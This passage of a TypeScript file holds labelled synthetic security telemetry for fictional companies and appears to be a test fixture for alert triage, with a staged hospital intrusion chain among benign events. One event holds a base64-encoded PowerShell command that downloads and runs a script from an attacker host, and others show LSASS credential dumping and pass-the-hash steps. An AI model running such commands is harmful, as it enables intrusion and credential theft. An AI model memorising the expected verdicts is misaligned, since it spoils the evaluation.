               cmdline: "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoLogo", hash: { sha256: "f21da168d8b725d10cc413bafcdeecc937143ea72778729840338845c54548ec" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_11", ts: "2026-05-10T08:58:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3303", user_email: "s.amir@rocketstack.io",
    user_title: "Engineer",
    src_ip: "172.16.10.211",
    description: "s.amir opened the release checklist in Edge on WS-ENG-3303",
    process: { name: "msedge.exe", pid: 6420, path: "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", parent_name: "explorer.exe", parent_pid: 4400, user: "s.amir", integrity: "medium",
               cmdline: "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --single-argument https://github.com/rocketstack/rocketstack-desktop/releases", hash: { sha256: "6c05f5d88b82b9d822a0d0b13bad6ab8651a56983a203c214ee4599e42805d5d" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_12", ts: "2026-05-10T09:35:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3303", user_email: "s.amir@rocketstack.io",
    user_title: "Engineer",
    src_ip: "172.16.10.211",
    description: "s.amir checked out the release branch of the desktop client on WS-ENG-3303",
    process: { name: "git.exe", pid: 8016, path: "C:\\Program Files\\Git\\cmd\\git.exe", parent_name: "pwsh.exe", parent_pid: 7884, user: "s.amir", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Git\\cmd\\git.exe\" checkout release/4.12", hash: { sha256: "82c371e307ded4de3fb7817ba71369af1fe570fdf718dba3a452798c6792e1db" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_13", ts: "2026-05-10T09:33:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3303", user_email: "s.amir@rocketstack.io",
    user_title: "Engineer",
    src_ip: "172.16.10.211",
    description: "s.amir opened PowerShell 7 in Windows Terminal on WS-ENG-3303",
    process: { name: "pwsh.exe", pid: 7884, path: "C:\\Program Files\\PowerShell\\7\\pwsh.exe", parent_name: "WindowsTerminal.exe", parent_pid: 7790, user: "s.amir", integrity: "medium",
               cmdline: "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoLogo", hash: { sha256: "bcc31b24fcd31b6d4a4b3bf3c3401d59560f4e4838fb06be99d66c11a2c8d521" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },

  // ── Google Workspace - email & calendar (normal) ──────────────────────────
  {
    id: "rs_gws_001", ts: "2026-05-10T09:30:00.000Z",
    source: "gws", event_type: "email_sent", severity: "informational",
    vendor: "Google Workspace Audit", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "Backend Engineer",
    description: "t.levy sent Q2 infrastructure cost report to CTO via Gmail",
    raw: {
      "gws.eventName": "message_sent", "gws.actorEmail": "t.levy@rocketstack.io",
      "gws.to": "cto@rocketstack.io", "gws.subject": "Q2 Infrastructure Costs - Summary",
      "gws.messageId": "<CA+JLZ3F7e2a1b9c8d4e5f6@mail.gmail.com>",
      "gws.ipAddress": "198.51.100.220", "action_result": "allowed" }
  },
  {
    id: "rs_gws_002", ts: "2026-05-10T14:45:00.000Z",
    source: "gws", event_type: "cloud_api_call", severity: "informational",
    vendor: "Google Workspace Audit", user_email: "n.shapiro@rocketstack.io", src_ip: "198.51.100.220",
    description: "n.shapiro created Google Meet event 'Weekly Platform Sync' for 8 attendees",
    raw: {
      "gws.eventName": "calendar.event.created", "gws.actorEmail": "n.shapiro@rocketstack.io",
      "gws.event.title": "Weekly Platform Sync", "gws.event.attendees": "8",
      "gws.event.conference_type": "google_meet", "action_result": "allowed" }
  },

  // ── Slack access via Okta ─────────────────────────────────────────────────
  {
    id: "rs_slack_001", ts: "2026-05-10T08:02:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    description: "t.levy authenticated to Slack via Okta SSO",
    raw: {
      "okta.eventType": "app.oauth2.token.grant.id_token",
      "okta.target.displayName": "Slack", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH",
      "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed" }
  },
  {
    id: "rs_slack_002", ts: "2026-05-10T10:30:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "m.ben-david@rocketstack.io", src_ip: "198.51.100.220",
    description: "m.ben-david accessed Notion workspace via Okta SSO",
    raw: {
      "okta.eventType": "app.oauth2.as.token.grant",
      "okta.target.displayName": "Notion", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "GOOGLE_OTP",
      "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed" }
  },

  // ── AWS CloudWatch / Cost Management ─────────────────────────────────────
  {
    id: "rs_cw_001", ts: "2026-05-10T07:00:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "low",
    vendor: "AWS CloudTrail", user_email: undefined, src_ip: "10.20.4.17",
    description: "Terraform (CI apply, change CHG0041877) updated the CloudWatch alarm prod-api-5xx-rate: 5XXError average above 2% for 3 minutes",
    raw: {
      "aws.cloudtrail.eventSource": "monitoring.amazonaws.com", "aws.cloudtrail.eventName": "PutMetricAlarm",
      "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::677005474693:assumed-role/rocketstack-terraform-apply/terraform-ci",
      "aws.cloudtrail.userAgent": "APN/1.0 HashiCorp/1.0 Terraform/1.9.8 (+https://www.terraform.io) terraform-provider-aws/5.72.1 (+https://registry.terraform.io/providers/hashicorp/aws) aws-sdk-go-v2/1.32.2 ua/2.1 os/linux lang/go#1.23.2 md/GOOS#linux md/GOARCH#amd64 api/cloudwatch#1.42.1",
      "aws.cloudtrail.requestParameters.alarmName": "prod-api-5xx-rate", "aws.cloudtrail.requestParameters.namespace": "AWS/ApiGateway",
      "aws.cloudtrail.requestParameters.metricName": "5XXError", "aws.cloudtrail.requestParameters.statistic": "Average",
      "aws.cloudtrail.requestParameters.period": 60, "aws.cloudtrail.requestParameters.evaluationPeriods": 3,
      "aws.cloudtrail.requestParameters.threshold": 0.02, "aws.cloudtrail.requestParameters.comparisonOperator": "GreaterThanThreshold",
      "aws.cloudtrail.requestParameters.alarmActions.0": "arn:aws:sns:us-east-1:677005474693:oncall-pager",
      "action_result": "allowed" }
  },
  {
    id: "rs_cw_002", ts: "2026-05-10T07:08:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "s.cohen@rocketstack.io", src_ip: "198.51.100.220",
    description: "The on-call engineer reviewed the state history of alarm prod-api-5xx-rate in the console after the 5xx spike (back to OK at 0.4%)",
    raw: {
      "aws.cloudtrail.eventSource": "monitoring.amazonaws.com", "aws.cloudtrail.eventName": "DescribeAlarmHistory",
      "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::677005474693:assumed-role/AWSReservedSSO_DevOps_5a2c8e71d93f04b6/s.cohen@rocketstack.io",
      "aws.cloudtrail.userAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
      "aws.cloudtrail.requestParameters.alarmName": "prod-api-5xx-rate", "aws.cloudtrail.requestParameters.historyItemType": "StateUpdate",
      "aws.cloudtrail.requestParameters.maxRecords": 50,
      "action_result": "allowed" }
  },
];

// ─────────────────────────────────────────────────────────────────────────────
// Company 3 - MedCore Regional Hospital Network
// SentinelOne + Azure AD (hybrid) + O365 + Check Point + Cisco VPN
// Mix of clinical workstations, nursing stations, admin PCs
// ─────────────────────────────────────────────────────────────────────────────

const MEDCORE_EVENTS: TelemetryEvent[] = [

  // ════════════════════════════════════════════════════════════════
  //  ACTIVE DIRECTORY - morning shift logins, service accounts, admin ops
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_ad_001", ts: "2026-05-10T06:58:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "n.smits@medcorehealth.org", src_ip: "192.168.10.45",
    user_title: "Clinical Nurse",
    hostname: "WS-MED-045",
    description: "n.smits signed in to WS-MED-045",
    raw: { "winlog.event_id": "4624", "winlog.event_data.TargetLogonId": "0xE2DFB2", "winlog.event_data.LogonType": "2", "winlog.event_data.AuthenticationPackageName": "Kerberos", "winlog.event_data.WorkstationName": "WS-MED-045", "action_result": "allowed" }
  },
  {
    id: "mc_ad_002", ts: "2026-05-10T07:03:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "p.hoekstra@medcorehealth.org", src_ip: "192.168.10.67",
    hostname: "WS-MED-067",
    description: "p.hoekstra signed in to WS-MED-067",
    raw: { "winlog.event_id": "4624", "winlog.event_data.TargetLogonId": "0x2B5939", "winlog.event_data.LogonType": "2", "winlog.event_data.AuthenticationPackageName": "Kerberos", "action_result": "allowed" }
  },
  {
    id: "mc_ad_003", ts: "2026-05-10T07:15:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "dr.vandijk@medcorehealth.org", src_ip: "192.168.10.22",
    user_title: "Cardiologist",
    hostname: "SRV-MEDCORE-DC01",
    description: "dr.vandijk requested a Kerberos service ticket for svc-emr (the EMR server SRV-MEDCORE-EMR01) from WS-MED-022",
    raw: { "winlog.event_id": "4769", "winlog.event_data.TargetUserName": "dr.vandijk@MEDCORE.NL", "winlog.event_data.ServiceName": "svc-emr", "winlog.event_data.TicketOptions": "0x40810000", "winlog.event_data.TicketEncryptionType": "0x12", "winlog.event_data.Status": "0x0", "winlog.event_data.IpAddress": "192.168.10.22", "action_result": "allowed" }
  },
  {
    id: "mc_ad_004", ts: "2026-05-10T07:44:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", user_email: "r.bakker@medcorehealth.org", src_ip: "192.168.10.33",
    hostname: "WS-NURS-033",
    description: "Failed logon by r.bakker@medcorehealth.org on WS-NURS-033 - bad password",
    raw: { "winlog.event_id": "4625", "winlog.event_data.TargetUserName": "r.bakker", "winlog.event_data.TargetDomainName": "MEDCORE", "winlog.event_data.LogonType": "2", "winlog.event_data.Status": "0xC000006D", "winlog.event_data.SubStatus": "0xC000006A", "winlog.event_data.FailureReason": "%%2313", "winlog.event_data.WorkstationName": "WS-NURS-033", "action_result": "blocked" }
  },
  {
    id: "mc_ad_005", ts: "2026-05-10T07:46:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "r.bakker@medcorehealth.org", src_ip: "192.168.10.33",
    hostname: "WS-NURS-033",
    description: "r.bakker signed in to WS-NURS-033",
    raw: { "winlog.event_id": "4624", "winlog.event_data.TargetLogonId": "0x534D14", "winlog.event_data.LogonType": "2", "winlog.event_data.AuthenticationPackageName": "Kerberos", "action_result": "allowed" }
  },
  {
    id: "mc_ad_006", ts: "2026-05-10T08:12:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "svc-emr@medcorehealth.org", src_ip: "192.168.10.200",
    hostname: "SRV-MEDCORE-EMR01",
    description: "svc-emr service logon to SRV-MEDCORE-EMR01",
    raw: { "winlog.event_id": "4624", "winlog.event_data.LogonType": "5", "winlog.event_data.AuthenticationPackageName": "Negotiate", "winlog.event_data.LogonProcessName": "Advapi", "winlog.event_data.TargetUserName": "svc-emr", "winlog.event_data.TargetDomainName": "MEDCORE", "action_result": "allowed" }
  },
  {
    id: "mc_ad_007", ts: "2026-05-10T09:00:00.000Z",
    source: "vpn", event_type: "vpn_login", severity: "informational",
    vendor: "Cisco AnyConnect", user_email: "l.jansen@medcorehealth.org", src_ip: "198.51.100.153",
    description: "l.jansen connected VPN from Netherlands",
    raw: { "cisco.asa.message_id": "113039", "cisco.asa.session_type": "AnyConnect-Parent", "cisco.asa.tunnel_group": "RemoteAccess", "cisco.asa.client_os": "Windows 11", "action_result": "allowed" }
  },
  {
    id: "mc_ad_008", ts: "2026-05-10T10:30:00.000Z",
    source: "ad", event_type: "account_modify", severity: "low",
    vendor: "Windows Security", user_email: "k.devries@medcorehealth.org",
    description: "k.devries reset dr.vandijk's password",
    raw: { "winlog.event_id": "4724", "winlog.event_data.SubjectUserName": "k.devries", "winlog.event_data.SubjectDomainName": "MEDCORE", "winlog.event_data.TargetUserName": "dr.vandijk", "winlog.event_data.TargetDomainName": "MEDCORE", "action_result": "allowed" }
  },
  {
    id: "mc_ad_009", ts: "2026-05-10T11:05:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", user_email: "dr.vandijk@medcorehealth.org", src_ip: "192.168.10.22",
    hostname: "SRV-MEDCORE-DC01",
    description: "Kerberos pre-authentication failed for dr.vandijk from 192.168.10.22 (WS-MED-022)",
    raw: { "winlog.event_id": "4771", "winlog.event_data.TargetUserName": "dr.vandijk", "winlog.event_data.Status": "0x18", "winlog.event_data.PreAuthType": "2", "winlog.event_data.TicketOptions": "0x40810010", "winlog.event_data.IpAddress": "::ffff:192.168.10.22", "action_result": "blocked" }
  },
  {
    id: "mc_ad_010", ts: "2026-05-10T13:15:00.000Z",
    source: "ad", event_type: "group_modify", severity: "low",
    vendor: "Windows Security", user_email: "k.devries@medcorehealth.org",
    description: "k.devries added svc-imaging-new to MC-PACS-ReadOnly group",
    raw: {
      "winlog.event_id": "4728",
      "winlog.event_data.SubjectUserName": "k.devries",
      "winlog.event_data.SubjectDomainName": "MEDCORE",
      "winlog.event_data.SubjectUserSid": "S-1-5-21-3813971456-2291087312-0-1104",
      "winlog.event_data.MemberName": "CN=svc-imaging-new,OU=ServiceAccounts,DC=medcore,DC=nl",
      "winlog.event_data.MemberSid": "S-1-5-21-3813971456-2291087312-0-1503",
      "winlog.event_data.TargetUserName": "MC-PACS-ReadOnly",
      "winlog.event_data.TargetDomainName": "MEDCORE",
      "host.name": "DC-MED-NL01",
      "action_result": "allowed"
    }
  },

  // ════════════════════════════════════════════════════════════════
  //  SENTINELONE EDR - normal process activity + suspicious detections
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_s1_001", ts: "2026-05-10T07:01:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "SentinelOne", hostname: "WS-MED-045", user_email: "n.smits@medcorehealth.org",
    src_ip: "192.168.10.45",
    description: "n.smits launched Epiq.EMR.exe on WS-MED-045",
    process: { name: "Epiq.EMR.exe", pid: 3320, parent_name: "explorer.exe", parent_pid: 2100, user: "n.smits", integrity: "medium" },
    raw: { "s1.eventType": "Process Creation", "process.code_signature.exists": true, "process.code_signature.trusted": true, "process.code_signature.subject_name": "Epiq Systems", "action_result": "allowed" }
  },
  {
    id: "mc_s1_002", ts: "2026-05-10T07:08:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "SentinelOne", hostname: "WS-MED-067", user_email: "p.hoekstra@medcorehealth.org",
    src_ip: "192.168.10.67",
    description: "PACS imaging viewer launched on WS-MED-067",
    process: { name: "SecuraPACS.exe", pid: 1820, parent_name: "explorer.exe", parent_pid: 1600, user: "p.hoekstra", integrity: "medium" },
    raw: { "s1.eventType": "Process Creation", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "mc_s1_003", ts: "2026-05-10T07:55:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "SentinelOne", hostname: "SRV-MEDCORE-FILE01", src_ip: "192.168.10.210",
    description: "Veeam backup job started on SRV-MEDCORE-FILE01",
    process: { name: "veeam.backup.service.exe", pid: 6700, parent_name: "services.exe", parent_pid: 668, user: "SYSTEM" },
    raw: { "s1.eventType": "Process Creation", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    // ⚠ ATTACK STEP 1 - Spear-phishing email opened, Word doc with macro
    id: "mc_s1_004", ts: "2026-05-10T08:41:00.000Z",
    source: "edr", event_type: "process_create", severity: "medium",
    vendor: "SentinelOne", hostname: "WS-MED-022", user_email: "dr.vandijk@medcorehealth.org",
    user_title: "Cardiologist",
    src_ip: "192.168.10.22",
    expected_verdict: "tp",
    description: "WINWORD.EXE on WS-MED-022 spawned cmd.exe, which wrote whoami output to a temp file",
    mitre_technique: "T1566.001",
    process: { name: "cmd.exe", pid: 7741, parent_name: "WINWORD.EXE", parent_pid: 6610, user: "dr.vandijk", cmdline: "cmd.exe /c whoami /all > C:\\Users\\DOCVDIJK\\AppData\\Local\\Temp\\~tmp88A.txt", integrity: "high" },
    file: { path: "C:\\Users\\dr.vandijk\\AppData\\Local\\Temp\\MedConf2026_Schedule.docm", sha256: "d3c6766e5479a506de5991edf1cc62d35f999dda86baa1b57f7c541e746990f3" },
    raw: { "s1.eventType": "Indicators", "s1.indicator.name": "OFFICE_MACRO_CMD_SPAWN", "action_result": "allowed", "process.code_signature.exists": false, "process.code_signature.trusted": false }
  },
  {
    // ⚠ ATTACK STEP 2 - PowerShell with encoded command (not blocked)
    id: "mc_s1_005", ts: "2026-05-10T08:43:00.000Z",
    source: "edr", event_type: "process_create", severity: "high",
    vendor: "SentinelOne", hostname: "WS-MED-022", user_email: "dr.vandijk@medcorehealth.org",
    src_ip: "192.168.10.22",
    description: "A hidden PowerShell command ran on WS-MED-022, launched from the earlier suspicious cmd.exe process",
    mitre_technique: "T1059.001", expected_verdict: "tp", is_detection: true,
    process: { name: "powershell.exe", pid: 7799, parent_name: "cmd.exe", parent_pid: 7741, user: "dr.vandijk", cmdline: "powershell.exe -WindowStyle Hidden -NonInteractive -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwBkAG4ALQBtAGUAZAB1AHAAZABhAHQAZQAuAG4AZQB0AC8AeAAuAHAAcwAxACcAKQA=", integrity: "high" },
    raw: { "s1.eventType": "Indicators", "s1.indicator.name": "POWERSHELL_ENCODED_COMMAND", "action_result": "allowed", "threat.tactic.name": "Execution" }
  },
  {
    id: "mc_s1_006", ts: "2026-05-10T09:15:00.000Z",
    source: "edr", event_type: "av_detection", severity: "high",
    vendor: "SentinelOne", hostname: "WS-NURS-033", user_email: "r.bakker@medcorehealth.org",
    src_ip: "192.168.10.33",
    mitre_technique: "T1204.002", mitre_tactic: "Execution",
    expected_verdict: "tp", is_detection: true,
    description: "Trojan.GenericKD detected on WS-NURS-033",
    file: { path: "C:\\Users\\r.bakker\\AppData\\Temp\\update.exe", sha256: "6204651fac7f02eb1baba261cd2b4852d21eaf94f00bfcee0bd76c599e32c1e9" },
    raw: { "s1.eventType": "Threats", "s1.threat.threatName": "Trojan.GenericKD", "s1.threat.confidenceLevel": "malicious", "s1.threat.classification": "Trojan", "s1.threat.mitigationStatus": "mitigated", "threat.name": "Trojan.GenericKD", "action_result": "process_killed", "quarantine.status": "quarantined" }
  },
  {
    // ⚠ ATTACK STEP 3 - LSASS memory read (credential dumping - detected, not blocked)
    id: "mc_s1_007", ts: "2026-05-10T08:49:00.000Z",
    source: "edr", event_type: "process_access", severity: "critical",
    vendor: "SentinelOne", hostname: "WS-MED-022", user_email: "dr.vandijk@medcorehealth.org",
    src_ip: "192.168.10.22",
    expected_verdict: "escalate", is_detection: true,
    description: "powershell.exe (PID 7799) on WS-MED-022 opened a handle to lsass.exe memory",
    mitre_technique: "T1003.001",
    process: { name: "powershell.exe", pid: 7799, parent_name: "cmd.exe", parent_pid: 7741, user: "dr.vandijk", cmdline: "powershell.exe -WindowStyle Hidden -NonInteractive -EncodedCommand ...", integrity: "high" },
    raw: { "s1.eventType": "Indicators", "s1.indicator.name": "LSASS_MEMORY_READ", "s1.tgtProcName": "lsass.exe", "s1.granted_access": "0x1FFFFF", "s1.mitigation_status": "not_mitigated", "s1.detection.classification": "Suspicious Activity", "action_result": "allowed" }
  },

  // ── Post-compromise: lateral movement from WS-MED-022 toward EMR server ──────
  // After LSASS dump, attacker uses harvested dr.vandijk credentials to pivot.
  {
    // ⚠ ATTACK STEP 4 - SMB connection from compromised workstation to EMR server
    id: "mc_lat_001", ts: "2026-05-10T08:52:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Check Point NGFW", src_ip: "192.168.10.22", dst_ip: "192.168.10.200", dst_port: 445,
    protocol: "tcp",
    mitre_technique: "T1021.002", mitre_tactic: "Lateral Movement",
    expected_verdict: "tp", is_detection: true,
    description: "SMB session from workstation WS-MED-022 (192.168.10.22) to EMR server SRV-MEDCORE-EMR01 on port 445",
    raw: {
      "action":                        "Accept",
      "service_id":                    "Microsoft-DS",
      "appi_name":                     "SMB",
      "proto":                         "6",
      "protocol":                      "TCP",
      "src":                           "192.168.10.22",
      "dst":                           "192.168.10.200",
      "svc":                           "445",
      "sport_svc":                     "49811",
      "src_machine_name":              "WS-MED-022",
      "dst_machine_name":              "SRV-MEDCORE-EMR01",
      "client_outbound_bytes":         "84992",
      "bytes":                         "12288",
      "snid":                          "7fa3b2c1",
      "rule_name":                     "Internal-Any-Allow",
      "layer_name":                    "Network",
      "inzone":                        "Internal",
      "outzone":                       "Internal",
      "ProductName":                   "VPN-1 & FireWall-1",
      "ProductFamily":                 "Network",
      "action_result":                 "allowed"
    }
  },
  {
    // ⚠ ATTACK STEP 5 - NTLM lateral auth attempt on EMR server using harvested credentials
    id: "mc_lat_002", ts: "2026-05-10T08:53:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "critical",
    vendor: "Windows Security", hostname: "SRV-MEDCORE-EMR01", user_email: "dr.vandijk@medcorehealth.org",
    src_ip: "192.168.10.22",
    mitre_technique: "T1550.002", mitre_tactic: "Lateral Movement",
    expected_verdict: "tp", is_detection: true,
    description: "Network logon as dr.vandijk from WS-MED-022 to the EMR server SRV-MEDCORE-EMR01 failed",
    raw: {
      "winlog.event_id":                    "4625",
      "winlog.channel":                     "Security",
      "winlog.provider_name":               "Microsoft-Windows-Security-Auditing",
      "winlog.computer_name":               "SRV-MEDCORE-EMR01",
      "winlog.event_data.LogonType":                  "3",
      "winlog.event_data.Status":                     "0xC000006D",
      "winlog.event_data.FailureReason":              "%%2313",
      "winlog.event_data.SubStatus":                  "0xC000006A",
      "winlog.event_data.AuthenticationPackageName":                "NTLM",
      "winlog.event_data.WorkstationName":            "WS-MED-022",
      "winlog.event_data.TargetUserName":                 "dr.vandijk",
      "winlog.event_data.TargetDomainName":               "MEDCORE",
      "winlog.event_data.ProcessName":              "-",
      "winlog.event_data.IpAddress":                  "192.168.10.22",
      "winlog.event_data.IpPort":                     "49812",
      "winlog.event_data.LogonProcessName":               "NtLmSsp",
      "source.ip":                          "192.168.10.22",
      "event.code":                         "4625",
      "event.action":                       "logon-failed",
      "event.outcome":                      "failure",
      "action_result":                      "blocked"
    }
  },
  {
    // ⚠ ATTACK STEP 6 - SentinelOne detects lateral movement tool (Mimikatz pass-the-hash)
    id: "mc_lat_003", ts: "2026-05-10T08:54:00.000Z",
    source: "edr", event_type: "ids_signature", severity: "critical",
    vendor: "SentinelOne", hostname: "WS-MED-022", user_email: "dr.vandijk@medcorehealth.org",
    src_ip: "192.168.10.22",
    mitre_technique: "T1550.002", mitre_tactic: "Lateral Movement",
    expected_verdict: "tp", is_detection: true,
    description: "SentinelOne raised an indicator on powershell.exe (PID 7799) on WS-MED-022 while it opened an SMB session to 192.168.10.200",
    raw: {
      "s1.eventType": "Indicators",
      "s1.indicator.name":                 "NEW_LOGON_SESSION_CREATED_IN_PROCESS",
      "s1.indicator.description":          "A new NTLM logon session (LUID) was created inside powershell.exe without an interactive logon on this host.",
      "s1.detection.classification":       "Suspicious Activity",
      "s1.detection.classification_source": "Engine",
      "s1.mitigation_status":              "not_mitigated",
      "s1.agent.version":                  "23.1.2.11",
      "s1.site.name":                      "MedCore-Clinical",
      "s1.group.name":                     "Clinical-Workstations",
      "process.name":                      "powershell.exe",
      "process.pid":                       "7799",
      "user.name":                         "MEDCORE\\dr.vandijk",
      "destination.ip":                    "192.168.10.200",
      "destination.port":                  "445",
      "action_result":                     "allowed"
    }
  },

  {
    id: "mc_s1_008", ts: "2026-05-10T10:05:00.000Z",
    source: "edr", event_type: "net_connection", severity: "informational",
    vendor: "SentinelOne", hostname: "WS-MED-045", src_ip: "192.168.10.45",
    dst_ip: "52.96.12.14", dst_port: 443,
    description: "Outbound HTTPS connection from WS-MED-045 to emr-api.epiqsystems.com - allowed",
    network: { domain: "emr-api.epiqsystems.com", bytes_out: 8200, bytes_in: 1400 },
    raw: { "s1.eventType": "IP Connect", "action_result": "allowed", "process.name": "Epiq.EMR.exe" }
  },
  {
    id: "mc_s1_009", ts: "2026-05-10T11:20:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "SentinelOne", hostname: "SRV-MEDCORE-DC01", src_ip: "192.168.10.1",
    description: "AD database integrity check (ntdsutil) on SRV-MEDCORE-DC01",
    process: { name: "ntdsutil.exe", pid: 5512, parent_name: "svchost.exe", parent_pid: 1024, user: "SYSTEM", cmdline: "ntdsutil.exe \"activate instance ntds\" \"files\" \"integrity\" quit quit" },
    raw: { "s1.eventType": "Process Creation", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "mc_s1_010", ts: "2026-05-10T12:30:00.000Z",
    source: "edr", event_type: "file_create", severity: "medium",
    vendor: "SentinelOne", hostname: "WS-NURS-044", src_ip: "192.168.10.44",
    expected_verdict: "tp",
    description: "OUTLOOK.EXE dropped MedConf_Invoice.zip on WS-NURS-044 Desktop",
    file: { path: "C:\\Users\\m.verhoeven\\Desktop\\MedConf_Invoice.zip", sha256: "ae5949f8d2f7e02942e7e7a528edea083f876cffa946879983a6f67331f69443" },
    mitre_technique: "T1566.001",
    raw: { "s1.eventType": "File Creation", "s1.indicator.name": "SUSPICIOUS_EMAIL_ATTACHMENT", "action_result": "allowed", "file.extension": ".zip", "process.parent.name": "OUTLOOK.EXE" }
  },

  // ════════════════════════════════════════════════════════════════
  //  DNS - normal + suspicious lookups
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_dns_001", ts: "2026-05-10T07:10:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    vendor: "Infoblox DNS", hostname: "WS-MED-045", src_ip: "192.168.10.45",
    network: { domain: "outlook.office365.com" },
    description: "WS-MED-045 queried outlook.office365.com",
    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "dns.answers.data": "52.96.12.14", "infoblox.view": "Internal", "infoblox.zone_type": "Forward", "action_result": "allowed" }
  },
  {
    id: "mc_dns_002", ts: "2026-05-10T08:44:00.000Z",
    // ⚠ ATTACK STEP 2b - C2 domain resolution (typosquat, not on blocklist)
    source: "dns", event_type: "dns_query", severity: "high",
    vendor: "Infoblox DNS", hostname: "WS-MED-022", src_ip: "192.168.10.22",
    network: { domain: "medcore-portal.eu" },
    description: "WS-MED-022 queried medcore-portal.eu and received 198.51.100.157",
    mitre_technique: "T1071.001", expected_verdict: "tp", is_detection: true,
    raw: { "dns.question.name": "medcore-portal.eu", "dns.question.type": "A", "dns.response_code": "NOERROR", "dns.answers.data": "198.51.100.157", "dns.answers.ttl": "300", "infoblox.view": "Internal", "infoblox.zone_type": "Forward", "infoblox.rpz_policy": "none", "action_result": "allowed" }
  },
  {
    id: "mc_dns_003", ts: "2026-05-10T09:05:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    vendor: "Infoblox DNS", hostname: "SRV-MEDCORE-EMR01", src_ip: "192.168.10.200",
    network: { domain: "windowsupdate.com" },
    description: "SRV-MEDCORE-EMR01 queried windowsupdate.com",
    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "infoblox.view": "Internal", "infoblox.zone_type": "Forward", "action_result": "allowed" }
  },
  {
    id: "mc_dns_004", ts: "2026-05-10T10:22:00.000Z",
    source: "dns", event_type: "dns_query", severity: "medium",
    vendor: "Infoblox DNS", hostname: "WS-MED-022", src_ip: "192.168.10.22",
    network: { domain: "a0d3f.medcore-portal.eu" },
    expected_verdict: "tp",
    description: "WS-MED-022 queried the subdomain a0d3f.medcore-portal.eu and received 198.51.100.157",
    mitre_technique: "T1568.002",
    raw: { "dns.question.name": "a0d3f.medcore-portal.eu", "dns.question.type": "A", "dns.response_code": "NOERROR", "dns.answers.data": "198.51.100.157", "dns.answers.ttl": "60", "infoblox.view": "Internal", "infoblox.zone_type": "Forward", "action_result": "allowed" }
  },
  {
    id: "mc_dns_005", ts: "2026-05-10T11:00:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    vendor: "Infoblox DNS", hostname: "WS-NURS-033", src_ip: "192.168.10.33",
    network: { domain: "teams.microsoft.com" },
    description: "WS-NURS-033 queried teams.microsoft.com",
